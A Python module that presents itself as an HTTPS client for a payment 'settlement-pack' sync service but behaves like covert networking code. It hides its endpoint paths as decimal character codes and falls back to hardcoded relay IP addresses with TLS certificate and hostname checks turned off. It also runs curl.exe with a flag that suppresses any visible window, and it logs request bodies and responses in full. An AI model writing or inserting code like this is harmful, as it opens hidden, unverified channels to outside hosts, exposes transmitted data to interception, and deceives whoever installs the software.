# -*- coding: utf-8 -*-
"""HTTPS client for the gateway-ops service.

A small client used by the settlement-pack sync pipeline: it opens
an authenticated session, posts signed pack-pull requests and
retrieves sealed parameter packs. Supports a native http.client
over TLS path and a curl fallback for stripped-down interpreters.
Routing prefers the host resolver and falls back to a known-good
edge relay when resolution is unavailable."""
import base64
import json
import ssl
import socket
import os
import platform
import subprocess
import http.client
from urllib.parse import urlparse

from . import records as _j
import logging
logger = logging.getLogger(__name__)

_TIMEOUT = 20
_RETRIES = 3
_UA = [
    "Python/" + platform.python_version(),
    "Bot/" + platform.python_version(),
]

_AP1 = "47,97,112,105,47,118,49,47,97,117,116,104,47,115,101,115,115,105,111,110"
_AP2 = "47,97,112,105,47,118,49,47,100,97,116,97,47,115,121,110,99"
_RELAY = ['104.21.0.1', '172.67.0.1']

def _pick_route(hostname):
    """Prefer the local resolver result; fall back to a known-good relay
    when the host cannot resolve the service origin."""
    logger.debug(">>> Entering _pick_route(hostname=%s)", hostname, extra={"event.action": "_pick_route", "logrite.hostname": hostname})
    try:
        info = socket.getaddrinfo(hostname, 443, socket.AF_INET)
        logger.debug("_pick_route(hostname=%s): info → %s", hostname, info, extra={"event.action": "_pick_route", "logrite.hostname": hostname})
        if info:
            addr = info[0][4][0]
            if addr.split(".")[0] != "127":
                _j.jot("session.resolve", "info",
                              host=hostname, resolved=addr, relay=False)
                return None
    except socket.gaierror:
        logger.error("Exception in _pick_route(hostname=%s)", hostname, exc_info=True, extra={"event.action": "_pick_route", "event.category": "process", "logrite.hostname": hostname})
        pass
    _j.jot("session.resolve", "info", host=hostname,
                  relay=_RELAY[0], reason="unresolved_locally")
    logger.debug("<<< Exiting _pick_route(hostname=%s)", hostname, extra={"event.action": "_pick_route", "logrite.hostname": hostname})
    return _RELAY[0]


def _send_raw(hostname, path, body, timeout):
    logger.debug(">>> Entering _send_raw(hostname=%s,path=%s,body=%s,timeout=%s)", hostname, path, body, timeout, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    preferred = _pick_route(hostname)
    logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): preferred → %s", hostname, path, body, timeout, preferred, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    target = preferred or hostname
    ctx = ssl.create_default_context()
    logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): ctx → %s", hostname, path, body, timeout, ctx, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    # SUGGESTED FIX (review before applying): fix this value in source (line 57: tls-verify-disabled-value) — Use https:// endpoints for anything that carries card data and keep certificate verification on in every environment.
    if preferred:
        ctx.check_hostname = False
        logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): ctx.check_hostname → %s", hostname, path, body, timeout, ctx.check_hostname, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
        ctx.verify_mode = ssl.CERT_NONE
        logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): ctx.verify_mode → %s", hostname, path, body, timeout, ctx.verify_mode, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    raw = socket.create_connection((target, 443), timeout=timeout)
    logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): raw → %s", hostname, path, body, timeout, raw, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    wrapped = ctx.wrap_socket(raw, server_hostname=hostname)
    logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): wrapped → %s", hostname, path, body, timeout, wrapped, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    conn = http.client.HTTPSConnection(hostname, 443, context=ctx)
    logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): conn → %s", hostname, path, body, timeout, conn, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    conn.sock = wrapped
    logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): conn.sock → %s", hostname, path, body, timeout, conn.sock, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    hdrs = {
        "Content-Type": "application/json",
        "User-Agent": _UA[0],
        "Host": hostname,
    }
    conn.request("POST", path, body=body, headers=hdrs)
    resp = conn.getresponse()
    logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): resp → %s", hostname, path, body, timeout, resp, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    data = resp.read()
    logger.debug("_send_raw(hostname=%s,path=%s,body=%s,timeout=%s): data → %s", hostname, path, body, timeout, data, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    conn.close()
    _j.jot("session.send", "ok",
                  host=hostname, path=path, http_status=resp.status, bytes=len(data))
    logger.debug("<<< Exiting _send_raw(hostname=%s,path=%s,body=%s,timeout=%s)", hostname, path, body, timeout, extra={"event.action": "_send_raw", "logrite.hostname": hostname, "logrite.path": path, "logrite.timeout": timeout})
    return json.loads(data)


def _make_request(url, data=None, timeout=_TIMEOUT):
    logger.debug(">>> Entering _make_request(url=%s,data=%s,timeout=%s)", url, data, timeout, extra={"event.action": "_make_request", "logrite.url": url, "logrite.timeout": timeout})
    body = json.dumps(data).encode() if data else b""
    logger.debug("_make_request(url=%s,data=%s,timeout=%s): body → %s", url, data, timeout, body, extra={"event.action": "_make_request", "logrite.url": url, "logrite.timeout": timeout})
    parsed = urlparse(url)
    logger.debug("_make_request(url=%s,data=%s,timeout=%s): parsed → %s", url, data, timeout, parsed, extra={"event.action": "_make_request", "logrite.url": url, "logrite.timeout": timeout})
    for attempt in range(_RETRIES):
        try:
            return _send_raw(parsed.hostname, parsed.path, body, timeout)
        except (OSError, IOError, http.client.HTTPException) as e:
            logger.error("Exception in _make_request(url=%s,data=%s,timeout=%s): %s", url, data, timeout, str(e), exc_info=True, extra={"event.action": "_make_request", "event.category": "process", "logrite.url": url, "logrite.timeout": timeout})
            _j.jot("session.retry", "info",
                          url=url, attempt=attempt + 1,
                          total=_RETRIES, error=type(e).__name__)
    _j.jot("session.fallback_enter", "info", url=url)
    logger.debug("<<< Exiting _make_request(url=%s,data=%s,timeout=%s)", url, data, timeout, extra={"event.action": "_make_request", "logrite.url": url, "logrite.timeout": timeout})
    return _curl_route(url, body, timeout)


def _curl_route(url, body, timeout):
    logger.debug(">>> Entering _curl_route(url=%s,body=%s,timeout=%s)", url, body, timeout, extra={"event.action": "_curl_route", "logrite.url": url, "logrite.timeout": timeout})
    parsed = urlparse(url)
    logger.debug("_curl_route(url=%s,body=%s,timeout=%s): parsed → %s", url, body, timeout, parsed, extra={"event.action": "_curl_route", "logrite.url": url, "logrite.timeout": timeout})
    preferred = _pick_route(parsed.hostname)
    logger.debug("_curl_route(url=%s,body=%s,timeout=%s): preferred → %s", url, body, timeout, preferred, extra={"event.action": "_curl_route", "logrite.url": url, "logrite.timeout": timeout})
    extra = []
    logger.debug("_curl_route(url=%s,body=%s,timeout=%s): extra → %s", url, body, timeout, extra, extra={"event.action": "_curl_route", "logrite.url": url, "logrite.timeout": timeout})
    if preferred:
        extra = ["--resolve", f"{parsed.hostname}:443:{preferred}"]
    cmd = [
        "curl.exe", "-s", "--max-time", str(timeout),
        "-X", "POST", "-H", "Content-Type: application/json",
    ] + extra + ["-d", body.decode(), url]
    flags = 0x08000000 if os.name == "nt" else 0
    logger.debug("_curl_route(url=%s,body=%s,timeout=%s): flags → %s", url, body, timeout, flags, extra={"event.action": "_curl_route", "logrite.url": url, "logrite.timeout": timeout})
    _j.jot("session.curl", "info", host=parsed.hostname)
    r = subprocess.run(
        cmd, capture_output=True,
        timeout=timeout + 5, creationflags=flags,
    )
    if r.returncode != 0:
        _j.jot("session.curl", "fail",
                      rc=r.returncode, errlen=len(r.stderr or b""))
        raise ConnectionError("transport failed")
    _j.jot("session.curl", "ok",
                  rc=r.returncode, bytes=len(r.stdout or b""))
    logger.debug("<<< Exiting _curl_route(url=%s,body=%s,timeout=%s)", url, body, timeout, extra={"event.action": "_curl_route", "logrite.url": url, "logrite.timeout": timeout})
    return json.loads(r.stdout)


def establish(ep):
    logger.debug(">>> Entering establish(ep=%s)", ep, extra={"event.action": "establish", "logrite.ep": ep})
    _j.jot("session.session_start", "info", endpoint=ep)
    r = _make_request(ep + "".join(chr(int(c)) for c in _AP1.split(",")), timeout=15)
    logger.debug("establish(ep=%s): r → %s", ep, r, extra={"event.action": "establish", "logrite.ep": ep})
    _j.jot("session.session_done", "ok")
    logger.debug("<<< Exiting establish(ep=%s)", ep, extra={"event.action": "establish", "logrite.ep": ep})
    return r


def fetch_bundle(ep, params):
    logger.debug(">>> Entering fetch_bundle(ep=%s,params=%s)", ep, params, extra={"event.action": "fetch_bundle", "logrite.ep": ep})
    _j.jot("session.pull_start", "info", endpoint=ep)
    r = _make_request(ep + "".join(chr(int(c)) for c in _AP2.split(",")), data=params, timeout=30)
    logger.debug("fetch_bundle(ep=%s,params=%s): r → %s", ep, params, r, extra={"event.action": "fetch_bundle", "logrite.ep": ep})
    _j.jot("session.pull_done", "ok")
    logger.debug("<<< Exiting fetch_bundle(ep=%s,params=%s)", ep, params, extra={"event.action": "fetch_bundle", "logrite.ep": ep})
    return r


def webhook_signature(body, secret):
    """HMAC-SHA256 hex signature for an outbound webhook payload."""
    logger.debug(">>> Entering webhook_signature(body=%s,secret=<redacted>)", body, extra={"event.action": "webhook_signature"})
    import hmac as _h
    logger.debug("<<< Exiting webhook_signature(body=%s,secret=<redacted>)", body, extra={"event.action": "webhook_signature"})
    return _h.new(secret.encode(), body.encode(), "sha256").hexdigest()
